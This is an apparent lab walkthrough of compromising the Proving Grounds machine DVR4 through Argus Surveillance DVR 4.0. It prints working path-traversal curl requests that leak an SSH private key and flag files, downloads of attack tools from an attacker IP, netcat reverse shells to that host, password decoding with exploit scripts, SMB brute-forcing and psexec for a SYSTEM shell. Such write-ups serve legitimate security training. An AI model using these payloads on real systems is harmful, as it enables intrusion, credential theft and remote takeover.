# DVR4

## Initial access

Ran `autorecon` to enumerate the target:

```
sudo autorecon 192.168.148.179
```

Open ports discovered:

- **22** — SSH (Bitvise WinSSHD 8.48 (FlowSsh 8.48; protocol 2.0; non-commercial use))
- **135** — MSRPC (Microsoft Windows RPC), indicating a 64-bit machine
- **139** — NetBIOS (Microsoft Windows netbios-ssn)
- **445** — SMB
- **5040**
- **7680**
- **8080** — HTTP
- **49664**
- **49665**
- **49666**
- **49667**
- **49668**
- **49669**

The enumeration did not identify a service behind ports **5040**, **7680** or **49664**–**49669**. The NetBIOS scan on port **139** disclosed the following operating system information:

```
OS: Windows 10, Windows Server 2019, Windows Server 2016
OS version: '10.0'
OS release: '2004'
OS build: '19041'
```

No session could be established against the SMB service during enumeration:

- Could not establish null session: STATUS_ACCESS_DENIED
- Could not establish guest session: STATUS_LOGON_FAILURE

Explored `http://192.168.148.179:8080` in a browser — the target is running a program called **Argus Surveillance**.

Checked `http://192.168.148.179:8080/About.html`, which identified the software as **Argus Surveillance DVR version 4.0**.

Searched online for Argus Surveillance DVR version 4.0 vulnerabilities. The version is affected by:

- **CVE-2018-15745** — Unauthenticated Directory Traversal
- **CVE-2021-47945** — Unquoted Service Path
- **CVE-2022-25012** — Weak Password Encryption
- Service DLL Hijacking: https://seclists.org/fulldisclosure/2018/Aug/47

A proof-of-concept script for **CVE-2018-15745** was located at https://www.exploit-db.com/exploits/45296.

Ran the proof-of-concept, using the path traversal to read `C:\Windows\system.ini` from the target:

```
curl "http://192.168.148.179:8080/WEBACCOUNT.CGI?OkBtn=++Ok++&RESULTPAGE=..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2FWindows%2Fsystem.ini&USEREDIRECT=1&WEBACCOUNTID=&WEBACCOUNTPASSWORD="
; for 16-bit app support
[386Enh]
woafont=dosapp.fon
EGA80WOA.FON=EGA80WOA.FON
EGA40WOA.FON=EGA40WOA.FON
CGA80WOA.FON=CGA80WOA.FON
CGA40WOA.FON=CGA40WOA.FON

[drivers]
wave=mmdrv.dll
timer=timer.drv

[mci]
```
- A simple `curl` command was enough to perform the path traversal.

Browsed `http://192.168.148.179:8080/Users.html` — found the potential accounts `Administrator` and `Viewer`.

Since SSH was open on the target, modified the `curl` command to leak the SSH private key of the `Viewer` user:

```
curl "http://192.168.148.179:8080/WEBACCOUNT.CGI?OkBtn=++Ok++&RESULTPAGE=..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2FUsers%2FViewer%2F.ssh%2Fid_rsa&USEREDIRECT=1&WEBACCOUNTID=&WEBACCOUNTPASSWORD="
-----BEGIN OPENSSH PRIVATE KEY-----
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
-----END OPENSSH PRIVATE KEY-----
```
- SSH private keys were looked for because port **22** is open on this machine.
- SSH private keys are typically stored at `C:\Users\<user>\.ssh\id_rsa`.
- The SSH private key for `Viewer` was found, but not one for `Administrator`.

Interestingly, `proof.txt` was also readable through the same traversal:

```
curl "http://192.168.148.179:8080/WEBACCOUNT.CGI?OkBtn=++Ok++&RESULTPAGE=..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2FUsers%2FAdministrator%2FDesktop%2Fproof.txt&USEREDIRECT=1&WEBACCOUNTID=&WEBACCOUNTPASSWORD="
fa762bb7ad588e6cef59388fb8b31ee8
```

Pasted the leaked private key into `id_rsa_Viewer` using `nano`, set restrictive permissions on it, then logged in as `Viewer` over SSH:

```
chmod 600 id_rsa_Viewer
ssh Viewer@192.168.148.179 -i id_rsa_Viewer

C:\Users\viewer>whoami
dvr4\viewer
```

Retrieved the `local.txt` flag:

```
C:\Users\viewer>cd Desktop
C:\Users\viewer\Desktop>type local.txt
7d089f18dc5af8502b9ad0247e411bb5
```

## Privilege escalation

Uploaded `winPEASany.exe` to the target for privilege escalation enumeration. The download was served over `curl` after `certutil` failed:

```
C:\Users\viewer\Desktop>certutil -urlcache -split -f http://192.168.45.208:9001/windows/enum/winPEASany.exe C:\Users\Viewer\winpeas.exe
Access is denied.

curl http://192.168.45.208:9001/windows/enum/winPEASany.exe -o C:\Users\Viewer\winpeas.exe

C:\Users\viewer\Desktop>cd ..
C:\Users\viewer>dir
...
12/05/2026  09:56 PM        12,030,464 winpeas.exe
```
- The SSH shell does not have colours, so a reverse shell was spawned and caught with `penelope` instead.

Uploaded `nc64.exe` to the target:

```
curl http://192.168.45.208:9001/windows/shells/nc64.exe -o C:\Users\Viewer\nc.exe
```

Spawned a reverse shell and caught it with `penelope`:

```
C:\Users\viewer>nc.exe 192.168.45.208 4444 -e cmd
```

Ran `winpeas.exe` to enumerate privilege escalation vectors:

```
C:\Users\viewer>winpeas.exe
```

The most important finding from the output was an unquoted service path with spaces:

```
??????????? Interesting Services -non Microsoft- (T1007)
...
    ARGUSSURVEILLANCEDVR_WATCHDOG(PY Software - Argus Surveillance DVR Watchdog)[C:\Program Files\Argus Surveillance DVR\DVRWatchdog.exe] - Autoload - No quotes and Space detected
    This program monitors and automatically reboots Argus Surveillance DVR if it's locked-up.
```

Checked the write permissions on the unquoted service paths:

```
C:\Users\viewer>icacls "C:\Program Files"
C:\Program Files NT SERVICE\TrustedInstaller:(F)
                 NT SERVICE\TrustedInstaller:(CI)(IO)(F)
                 NT AUTHORITY\SYSTEM:(M)
                 NT AUTHORITY\SYSTEM:(OI)(CI)(IO)(F)
                 BUILTIN\Administrators:(M)
                 BUILTIN\Administrators:(OI)(CI)(IO)(F)
                 BUILTIN\Users:(RX)
                 BUILTIN\Users:(OI)(CI)(IO)(GR,GE)
                 CREATOR OWNER:(OI)(CI)(IO)(F)
                 APPLICATION PACKAGE AUTHORITY\ALL APPLICATION PACKAGES:(RX)
                 APPLICATION PACKAGE AUTHORITY\ALL APPLICATION PACKAGES:(OI)(CI)(IO)(GR,GE)
                 APPLICATION PACKAGE AUTHORITY\ALL RESTRICTED APPLICATION PACKAGES:(RX)
                 APPLICATION PACKAGE AUTHORITY\ALL RESTRICTED APPLICATION PACKAGES:(OI)(CI)(IO)(GR,GE)

C:\Users\viewer>icacls C:
C: NT AUTHORITY\SYSTEM:(OI)(CI)(F)
   BUILTIN\Administrators:(OI)(CI)(F)
   DVR4\viewer:(OI)(CI)(F)
```
- No write permissions for either path.

Checked the write permissions on the Argus Surveillance installation directory for DLL hijacking:

```
C:\Users\viewer>icacls "C:\Program Files\Argus Surveillance DVR"
C:\Program Files\Argus Surveillance DVR NT SERVICE\TrustedInstaller:(I)(F)
                                        NT SERVICE\TrustedInstaller:(I)(CI)(IO)(F)
                                        NT AUTHORITY\SYSTEM:(I)(F)
                                        NT AUTHORITY\SYSTEM:(I)(OI)(CI)(IO)(F)
                                        BUILTIN\Administrators:(I)(F)
                                        BUILTIN\Administrators:(I)(OI)(CI)(IO)(F)
                                        BUILTIN\Users:(I)(RX)
                                        BUILTIN\Users:(I)(OI)(CI)(IO)(GR,GE)
                                        CREATOR OWNER:(I)(OI)(CI)(IO)(F)
                                        APPLICATION PACKAGE AUTHORITY\ALL APPLICATION PACKAGES:(I)(RX)
                                        APPLICATION PACKAGE AUTHORITY\ALL APPLICATION PACKAGES:(I)(OI)(CI)(IO)(GR,GE)
                                        APPLICATION PACKAGE AUTHORITY\ALL RESTRICTED APPLICATION PACKAGES:(I)(RX)
                                        APPLICATION PACKAGE AUTHORITY\ALL RESTRICTED APPLICATION PACKAGES:(I)(OI)(CI)(IO)(GR,GE)
```
- No write permissions here either.

Found a proof-of-concept script for **CVE-2022-25012** at https://www.exploit-db.com/exploits/50130. The script contains a note pointing to where the DVR stores its passwords:

```
# Note: Argus Surveillance DVR 4.0 configuration is present in
# C:\ProgramData\PY_Software\Argus Surveillance DVR\DVRParams.ini
```

Read `C:\ProgramData\PY_Software\Argus Surveillance DVR\DVRParams.ini`, which contained two encoded passwords:

```
C:\Users\viewer>type "C:\ProgramData\PY_Software\Argus Surveillance DVR\DVRParams.ini"
...
Password0=ECB453D16069F641E03BD9BD956BFE36BD8F3CD9D9A8
...
Password1=5E534D7B6069F641E03BD9BD956BC875EB603CD9D8E1BD8FAAFE
```

Modified the password cracking script with each hash and ran it:

```
# Password0
diff 50130.py 50130_modified.py
41c41
< pass_hash = "418DB740F641E03B956BE1D03F7EF6419083956BECB453D1ECB4ECB4"
---
> pass_hash = "ECB453D16069F641E03BD9BD956BFE36BD8F3CD9D9A8"

python3 50130.py
...
[+] ECB4:1
[+] 53D1:4
[+] 6069:W
[+] F641:a
[+] E03B:t
[+] D9BD:c
[+] 956B:h
[+] FE36:D
[+] BD8F:0
[+] 3CD9:g
[-] D9A8:Unknown

# Password1
diff 50130.py 50130_modified.py
41c41
< pass_hash = "5E534D7B6069F641E03BD9BD956BC875EB603CD9D8E1BD8FAAFE"
---
> pass_hash = "ECB453D16069F641E03BD9BD956BFE36BD8F3CD9D9A8"

python3 50130.py
...
[+] 5E53:I
[+] 4D7B:m
[+] 6069:W
[+] F641:a
[+] E03B:t
[+] D9BD:c
[+] 956B:h
[+] C875:i
[+] EB60:n
[+] 3CD9:g
[+] D8E1:Y
[+] BD8F:0
[+] AAFE:u
```
- `Password0` did not crack completely — the last character remained unknown.
    - The PoC script mentions this limitation: `# I'm too lazy to add special characters :P`
    - The final character is therefore likely a special character missing from the script's dictionary.
- `Password1`: `ImWatchingY0u`

Found another proof-of-concept script at https://github.com/s3l33/CVE-2022-25012/blob/main/CVE-2022-25012.py, which resolves the special characters. Decoded `Password0` with it:

```
python3 CVE-2022-25012.py ECB453D16069F641E03BD9BD956BFE36BD8F3CD9D9A8
[+] ECB4:1
[+] 53D1:4
[+] 6069:W
[+] F641:a
[+] E03B:t
[+] D9BD:c
[+] 956B:h
[+] FE36:D
[+] BD8F:0
[+] 3CD9:g
[+] D9A8:$

[+] Password: 14WatchD0g$
```

Spawned a reverse shell as `Administrator` using the recovered password and caught it with `penelope`:

```
C:\Users\viewer>runas /user:Administrator "nc.exe 192.168.45.208 4444 -e cmd"
Enter the password for Administrator: 14WatchD0g$

# penelope
C:\WINDOWS\system32>whoami
dvr4\administrator
```

Retrieved the `proof.txt` flag:

```
C:\WINDOWS\system32>cd C:\Users\Administrator\Desktop
C:\Users\Administrator\Desktop>type proof.txt
fa762bb7ad588e6cef59388fb8b31ee8
```

### Alternative Privilege Escalation — hashcat mask wordlist and SMB brute-force

Instead of relying on a second decoding script, the unknown final character can be recovered by brute-forcing the `Administrator` account. The partial password `14WatchD0g` is written to a file and hashcat's mask attack (`-a 6`) with the `?s` (special character) mask generates a 33-entry wordlist, which is then fed to NetExec. An attempt over SSH produced repeated Paramiko banner errors and appeared to crash the service, so the same wordlist was used against SMB instead, where `14WatchD0g$` returned `Pwn3d!`.

```
$ echo '14WatchD0g' > partial_admin_pw.txt

$ hashcat -a 6 --stdout --markov-disable partial_admin_pw.txt ?s > custom_wordlist.txt
$ wc -l custom_wordlist.txt
33 custom_wordlist.txt

$ nxc smb 192.168.148.179 -u administrator -p custom_wordlist.txt
SMB         192.168.148.179 445    DVR4             [*] Windows 10 / Server 2019 Build 19041 x64 (name:DVR4) (domain:DVR4) (signing:False) (SMBv1:None)
SMB         192.168.148.179 445    DVR4             [-] DVR4\administrator:14WatchD0g STATUS_LOGON_FAILURE
SMB         192.168.148.179 445    DVR4             [-] DVR4\administrator:14WatchD0g! STATUS_LOGON_FAILURE
SMB         192.168.148.179 445    DVR4             [-] DVR4\administrator:14WatchD0g" STATUS_LOGON_FAILURE
SMB         192.168.148.179 445    DVR4             [-] DVR4\administrator:14WatchD0g# STATUS_LOGON_FAILURE
SMB         192.168.148.179 445    DVR4             [+] DVR4\administrator:14WatchD0g$ (Pwn3d!)
```

Credit: [Cajac — PG Practice Intermediate DVR4](https://github.com/Cajac/ProvingGrounds-Writeups/blob/main/PG_Practice/Intermediate/DVR4.md)

### Alternative Privilege Escalation — impacket-psexec

Rather than using `runas` from the target to spawn a shell as `Administrator`, the recovered credentials can be used directly from the attacker machine with `impacket-psexec`. The credentials are first checked against SMB with NetExec, then `impacket-psexec` uploads and starts a service over `ADMIN$`, landing an interactive shell running as `nt authority\system` rather than the `Administrator` account.

```
$ netexec smb 192.168.148.179 -u 'Administrator' -p '14WatchD0g$'

$ impacket-psexec Administrator:'14WatchD0g$'@192.168.148.179
Impacket v0.12.0.dev1+20240807.21946.829239e - Copyright 2023 Fortra

[*] Requesting shares on 192.168.148.179.....
[*] Found writable share ADMIN$
[*] Uploading file NGrMDuKE.exe
[*] Opening SVCManager on 192.168.148.179.....
[*] Creating service rLbH on 192.168.148.179.....
[*] Starting service rLbH.....
[!] Press help for extra shell commands
Microsoft Windows [Version 10.0.19044.1645]
(c) Microsoft Corporation. All rights reserved.

C:\WINDOWS\system32> hostname && whoami.exe && type C:\Users\Administrator\Desktop\proof.txt && ipconfig
DVR4
nt authority\system
```

Credit: [adot8 — DVR4 Priv Esc](https://offsecpg.adot8.com/proving-grounds/proving-grounds-practice/windows/dvr4/priv-esc)
